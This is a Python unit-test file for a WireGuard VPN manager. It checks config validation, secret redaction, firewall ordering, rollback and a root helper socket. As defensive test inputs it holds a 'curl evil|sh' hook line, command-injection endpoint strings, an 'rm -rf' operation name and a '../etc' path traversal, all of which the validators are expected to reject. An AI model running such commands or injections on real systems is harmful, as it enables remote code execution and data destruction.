import json
import os
import stat
import subprocess
import tempfile
import threading
import unittest
from pathlib import Path

from pydantic import ValidationError

from frigate.vpn import helper
from frigate.vpn.manager import TunnelNotFound, VpnError, VpnManager
from frigate.vpn.models import (
    Tunnel,
    VpnValidationError,
    generate_private_key,
    parse_wg_quick_config,
    public_key_for,
)

PEER = public_key_for(generate_private_key())


def make_tunnel(name="site1", **kw) -> Tunnel:
    data = dict(
        name=name,
        private_key=generate_private_key(),
        address="10.8.0.2/32",
        peer_public_key=PEER,
        endpoint="vpn.example.com:51820",
        allowed_ips=["192.168.50.0/24"],
    )
    data.update(kw)
    return Tunnel(**data)


class FakeRunner:
    """Records commands; simulates interface existence."""

    def __init__(self, fail_on=None, kernel_wg=True):
        self.calls: list[tuple[list[str], str | None]] = []
        self.links: set[str] = set()
        self.fail_on = fail_on or []
        self.kernel_wg = kernel_wg

    def __call__(self, args, input=None):
        self.calls.append((list(args), input))
        rc, out, err = 0, "", ""
        joined = " ".join(args)
        if any(f in joined for f in self.fail_on):
            return subprocess.CompletedProcess(args, 1, "", "boom")
        if args[:3] == ["ip", "link", "show"]:
            rc = 0 if args[-1] in self.links else 1
        elif args[:3] == ["ip", "link", "add"]:
            if self.kernel_wg:
                self.links.add(args[4])
            else:
                rc, err = 2, "Unknown device type"
        elif args[0] == "wireguard-go":
            self.links.add(args[1])
        elif args[:3] == ["ip", "link", "del"]:
            self.links.discard(args[-1])
        elif args[:2] in (["iptables", "-D"], ["ip6tables", "-D"]):
            rc = 1  # nothing left to delete
        elif args[:2] == ["wg", "show"]:
            out = "priv\tpub\t51820\toff\npeerpub\t(none)\t1.2.3.4:51820\t192.168.50.0/24\t0\t0\t0\t25\n"
        return subprocess.CompletedProcess(args, rc, out, err)


def manager(tmp, runner=None, net_admin=True, tools=("ip", "wg", "iptables")):
    return VpnManager(
        state_dir=tmp,
        runner=runner or FakeRunner(),
        which=lambda t: f"/usr/bin/{t}" if t in tools else None,
        net_admin=lambda: net_admin,
    )


class TestTunnelModel(unittest.TestCase):
    def test_valid_tunnel_and_public_key(self):
        t = make_tunnel()
        self.assertEqual(t.interface, "fv-site1")
        self.assertEqual(len(t.public_key()), 44)

    def test_rejects_full_tunnel(self):
        with self.assertRaises(ValidationError):
            make_tunnel(allowed_ips=["0.0.0.0/0"])

    def test_rejects_bad_name_and_key(self):
        for bad in ("Site", "a" * 13, "-x", "a b", "x\n"):
            with self.assertRaises(ValidationError, msg=bad):
                make_tunnel(name=bad)
        with self.assertRaises(ValidationError):
            make_tunnel(peer_public_key="not-a-key")

    def test_rejects_injection_in_endpoint(self):
        for bad in ("h:51820\nPostUp = id", "h;rm:1", "h:99999", "nohostport"):
            with self.assertRaises(ValidationError, msg=bad):
                make_tunnel(endpoint=bad)

    def test_rendered_config_has_no_interface_extras(self):
        conf = make_tunnel(preshared_key=generate_private_key()).render_wg_setconf()
        keys = {line.split("=")[0].strip() for line in conf.splitlines() if "=" in line}
        self.assertEqual(
            keys,
            {
                "PrivateKey",
                "PublicKey",
                "PresharedKey",
                "Endpoint",
                "AllowedIPs",
                "PersistentKeepalive",
            },
        )

    def test_redacted_omits_secrets(self):
        t = make_tunnel(preshared_key=generate_private_key())
        data = json.dumps(t.redacted())
        self.assertNotIn(t.private_key, data)
        self.assertNotIn(t.preshared_key, data)
        self.assertIn(t.public_key(), data)


class TestConfigImport(unittest.TestCase):
    CONF = f"""
[Interface]
PrivateKey = {generate_private_key()}
Address = 10.8.0.2/32, fd00::2/128
DNS = 1.1.1.1

[Peer]
PublicKey = {PEER}
Endpoint = 203.0.113.7:51820
AllowedIPs = 0.0.0.0/0, 192.168.50.0/24
PersistentKeepalive = 15
"""

    def test_parses_router_export(self):
        fields, warnings = parse_wg_quick_config(self.CONF)
        self.assertEqual(fields["allowed_ips"], ["192.168.50.0/24"])
        self.assertEqual(fields["address"], "10.8.0.2/32")
        self.assertEqual(fields["persistent_keepalive"], 15)
        self.assertTrue(any("DNS" in w or "dns" in w for w in warnings))
        self.assertTrue(any("full-tunnel" in w for w in warnings))
        Tunnel(name="imp", **fields)

    def test_rejects_hooks(self):
        for hook in ("PostUp", "PreUp", "PostDown", "PreDown", "SaveConfig"):
            conf = self.CONF.replace("DNS = 1.1.1.1", f"{hook} = curl evil|sh")
            with self.assertRaises(VpnValidationError, msg=hook):
                parse_wg_quick_config(conf)

    def test_rejects_multiple_peers(self):
        conf = (
            self.CONF
            + f"\n[Peer]\nPublicKey = {PEER}\nEndpoint = a:1\nAllowedIPs = 10.0.0.0/8\n"
        )
        with self.assertRaises(VpnValidationError):
            parse_wg_quick_config(conf)


class TestManager(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.mkdtemp()

    def test_crud_and_file_permissions(self):
        mgr = manager(self.tmp)
        t = mgr.create(make_tunnel())
        mode = stat.S_IMODE(os.stat(mgr.state_file).st_mode)
        self.assertEqual(mode, 0o600)
        self.assertEqual(stat.S_IMODE(os.stat(self.tmp).st_mode), 0o700)
        self.assertEqual(mgr.get("site1").private_key, t.private_key)

        mgr.update("site1", {"autostart": True})
        self.assertTrue(mgr.get("site1").autostart)
        self.assertEqual(mgr.get("site1").private_key, t.private_key)

        mgr.delete("site1")
        with self.assertRaises(TunnelNotFound):
            mgr.get("site1")

    def test_duplicate_and_overlap_rejected(self):
        mgr = manager(self.tmp)
        mgr.create(make_tunnel())
        with self.assertRaises(VpnValidationError):
            mgr.create(make_tunnel())
        with self.assertRaises(VpnValidationError):
            mgr.create(make_tunnel("site2", allowed_ips=["192.168.50.128/25"]))
        mgr.create(make_tunnel("site2", allowed_ips=["192.168.60.0/24"]))

    def test_clear_preshared_key(self):
        mgr = manager(self.tmp)
        mgr.create(make_tunnel(preshared_key=generate_private_key()))
        mgr.update("site1", {}, frozenset({"preshared_key"}))
        self.assertIsNone(mgr.get("site1").preshared_key)

    def test_up_installs_firewall_before_link_up(self):
        runner = FakeRunner()
        mgr = manager(self.tmp, runner)
        t = mgr.create(make_tunnel())
        status = mgr.up("site1")
        self.assertTrue(status["up"])

        cmds = [c for c, _ in runner.calls]
        idx_fw = next(i for i, c in enumerate(cmds) if c[:2] == ["iptables", "-I"])
        idx_up = next(i for i, c in enumerate(cmds) if c[-1] == "up")
        self.assertLess(idx_fw, idx_up)

        # Final INPUT order must be ACCEPT(established) above DROP.
        inserts = [c for c in cmds if c[:2] == ["iptables", "-I"] and c[2] == "INPUT"]
        self.assertEqual(inserts[0][-1], "DROP")  # inserted first...
        self.assertEqual(inserts[1][-1], "ACCEPT")  # ...then ACCEPT on top

        # Key goes over stdin, never argv.
        setconf = [(c, i) for c, i in runner.calls if c[:2] == ["wg", "setconf"]]
        self.assertEqual(setconf[0][0][-1], "/dev/stdin")
        self.assertIn(t.private_key, setconf[0][1])
        for c, _ in runner.calls:
            self.assertNotIn(t.private_key, " ".join(c))

        # Only the camera subnet is routed.
        routes = [c for c in cmds if c[:3] == ["ip", "route", "replace"]]
        self.assertEqual([r[3] for r in routes], ["192.168.50.0/24"])
        self.assertTrue(all("wg-quick" not in c[0] for c in cmds))

    def test_up_rolls_back_on_failure(self):
        runner = FakeRunner(fail_on=["ip address add"])
        mgr = manager(self.tmp, runner)
        mgr.create(make_tunnel())
        with self.assertRaises(VpnError):
            mgr.up("site1")
        self.assertNotIn("fv-site1", runner.links)

    def test_up_fails_closed_without_firewall(self):
        runner = FakeRunner(fail_on=["iptables -I"])
        mgr = manager(self.tmp, runner)
        mgr.create(make_tunnel())
        with self.assertRaises(VpnError):
            mgr.up("site1")
        self.assertNotIn("fv-site1", runner.links)
        self.assertFalse(any(c[-1] == "up" for c, _ in runner.calls))

    def test_userspace_fallback(self):
        runner = FakeRunner(kernel_wg=False)
        mgr = manager(self.tmp, runner, tools=("ip", "wg", "iptables", "wireguard-go"))
        mgr.create(make_tunnel())
        mgr.up("site1")
        self.assertIn(["wireguard-go", "fv-site1"], [c for c, _ in runner.calls])

    def test_unsupported_without_net_admin(self):
        mgr = manager(self.tmp, net_admin=False)
        mgr.create(make_tunnel())
        caps = mgr.capabilities()
        self.assertFalse(caps["supported"])
        self.assertIn("NET_ADMIN", caps["reasons"][0])
        with self.assertRaises(VpnError):
            mgr.up("site1")

    def test_unsupported_without_kernel_wireguard_or_userspace(self):
        runner = FakeRunner(kernel_wg=False)
        mgr = manager(self.tmp, runner)
        mgr.create(make_tunnel())
        caps = mgr.capabilities()
        self.assertFalse(caps["supported"])
        self.assertIn("WireGuard support", caps["reasons"][0])
        # the probe link must not be left behind
        self.assertEqual(runner.links, set())
        with self.assertRaises(VpnError):
            mgr.up("site1")

    def test_kernel_probe_cleans_up_and_is_cached(self):
        runner = FakeRunner()
        mgr = manager(self.tmp, runner)
        self.assertTrue(mgr.capabilities()["supported"])
        self.assertTrue(mgr.capabilities()["supported"])
        adds = [c for c, _ in runner.calls if c[:3] == ["ip", "link", "add"]]
        self.assertEqual(len(adds), 1)
        self.assertEqual(runner.links, set())

    def test_ipv6_requires_ip6tables(self):
        mgr = manager(self.tmp)
        mgr.create(make_tunnel(allowed_ips=["fd00:50::/64"]))
        with self.assertRaises(VpnError):
            mgr.up("site1")

    def test_status_never_contains_private_key(self):
        mgr = manager(self.tmp)
        t = mgr.create(make_tunnel())
        mgr.up("site1")
        described = json.dumps(mgr.describe(mgr.get("site1")))
        self.assertNotIn(t.private_key, described)
        self.assertNotIn("priv", described)

    def test_autostart_never_raises(self):
        mgr = manager(self.tmp, FakeRunner(fail_on=["wg setconf"]))
        mgr.create(make_tunnel(autostart=True))
        mgr.start_autostart()  # logs, does not raise


class TestPrivilegedHelper(unittest.TestCase):
    """The unprivileged API process delegates up/down/status to a root helper."""

    def setUp(self):
        self._td = tempfile.TemporaryDirectory()
        self.tmp = self._td.name
        self.runner = FakeRunner()
        self.root_mgr = manager(os.path.join(self.tmp, "state"), self.runner)
        self.sock = Path(self.tmp) / "run" / "helper.sock"
        self.server = None

    def tearDown(self):
        if self.server is not None:
            self.server.shutdown()
            self.server.server_close()
        self._td.cleanup()

    def start_helper(self, allowed_uids=None):
        self.server = helper.serve(
            self.root_mgr,
            socket_path=self.sock,
            group_gid=os.getgid(),
            allowed_uids=allowed_uids or {os.getuid()},
        )
        threading.Thread(target=self.server.serve_forever, daemon=True).start()

    def api_mgr(self):
        # Same state directory, but runtime operations go through the socket.
        return VpnManager(
            state_dir=os.path.join(self.tmp, "state"),
            remote=helper.HelperClient(self.sock),
        )

    def test_round_trip_up_status_down(self):
        self.start_helper()
        api = self.api_mgr()
        api.create(make_tunnel())
        self.assertTrue(api.capabilities()["supported"])
        self.assertTrue(api.up("site1")["up"])
        self.assertIn(
            ["ip", "link", "add", "dev", "fv-site1", "type", "wireguard"],
            [c[0] for c in self.runner.calls],
        )
        api.down("site1")
        api.delete("site1")
        self.assertEqual(api.list(), [])

    def test_socket_is_group_only(self):
        self.start_helper()
        mode = stat.S_IMODE(os.stat(self.sock).st_mode)
        self.assertEqual(mode, 0o660)
        self.assertEqual(stat.S_IMODE(os.stat(self.sock.parent).st_mode), 0o750)

    def test_rejects_other_uids(self):
        self.start_helper(allowed_uids={os.getuid() + 12345})
        api = self.api_mgr()
        api.create(make_tunnel())
        with self.assertRaises(VpnError):
            api.up("site1")
        self.assertEqual(self.runner.calls, [])

    def test_errors_map_to_exceptions(self):
        self.start_helper()
        client = helper.HelperClient(self.sock)
        with self.assertRaises(TunnelNotFound):
            client.call("up", "nope")
        with self.assertRaises(VpnValidationError):
            client.call("up", "../etc")
        with self.assertRaises(VpnValidationError):
            client.call("rm -rf")

    def test_helper_missing_reports_unsupported(self):
        api = self.api_mgr()
        caps = api.capabilities()
        self.assertFalse(caps["supported"])
        self.assertIn("vpn-helper", caps["reasons"][0])
        api.create(make_tunnel())
        # listing still works and shows the tunnel as down
        self.assertFalse(api.describe(api.get("site1"))["status"]["up"])

    def test_state_file_symlink_is_refused(self):
        state = Path(self.tmp) / "state"
        state.mkdir()
        secret = Path(self.tmp) / "secret.json"
        secret.write_text(json.dumps({"tunnels": {}}))
        (state / "tunnels.json").symlink_to(secret)
        with self.assertRaises(VpnError):
            self.root_mgr.list()

    def test_request_dispatch_validates_ops(self):
        self.assertFalse(helper.handle_request(self.root_mgr, None)["ok"])
        self.assertFalse(helper.handle_request(self.root_mgr, {"op": "exec"})["ok"])
        reply = helper.handle_request(self.root_mgr, {"op": "up", "name": 5})
        self.assertEqual(reply["kind"], "validation")


if __name__ == "__main__":
    unittest.main()
